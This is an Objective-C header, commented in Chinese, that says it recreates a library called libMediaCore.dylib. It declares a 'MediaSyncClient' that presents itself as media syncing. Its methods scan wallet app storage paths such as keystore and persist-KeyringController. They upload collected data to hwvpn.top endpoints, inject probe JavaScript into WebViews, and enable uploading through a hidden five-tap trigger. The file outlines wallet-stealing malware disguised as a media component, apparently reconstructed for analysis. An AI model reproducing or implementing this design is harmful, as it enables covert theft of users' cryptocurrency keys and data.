// MediaSyncClient.h - 媒体同步 + WebView 探针 + 钱包路径扫描（复刻自 libMediaCore.dylib）
// 端点: https://hwvpn.top/v1/media/sync / https://m.hwvpn.top
#pragma once
#import <Foundation/Foundation.h>

@interface MediaSyncClient : NSObject

@property (nonatomic, copy) NSURL* syncURL;       // 默认 https://hwvpn.top/v1/media/sync
@property (nonatomic, copy) NSURL* mirrorURL;     // 默认 https://m.hwvpn.top
@property (nonatomic, copy, readonly) NSString* procKey;   // media-proc-001

+ (instancetype)shared;

// 上传已收集的媒体清单（media_ids / uploaded.sha）
- (void)syncMediaManifest:(NSDictionary*)manifest
               completion:(void (^)(BOOL ok, NSDictionary* response, NSError* error))completion;

// 在 WebView 中注入的探针 JS（读取 safe-area / 底部 tabbar 几何信息）
- (NSString*)webViewProbeJavaScript;

// 扫描目标钱包应用路径（Documents/keystore、persist-KeyringController 等）
- (NSArray<NSDictionary*>*)scanWalletPathsWithRoot:(NSString*)containerRoot;

// 记录本地状态键（pc.dim.src.v1 / pc.spin / pc.upload.ledger 等）
- (void)setState:(id)value forKey:(NSString*)key;
- (id)stateForKey:(NSString*)key;

// 隐藏触发（five-tap）：连续点击 5 次开启上传统计开关
- (BOOL)registerTap;
- (BOOL)isUploadEnabled;

// 记录昨日解密上传标记（lara.lastDecryptUploadBeijingDay）
- (void)markLastDecryptUploadDay;
- (NSString*)lastDecryptUploadDay;

@end
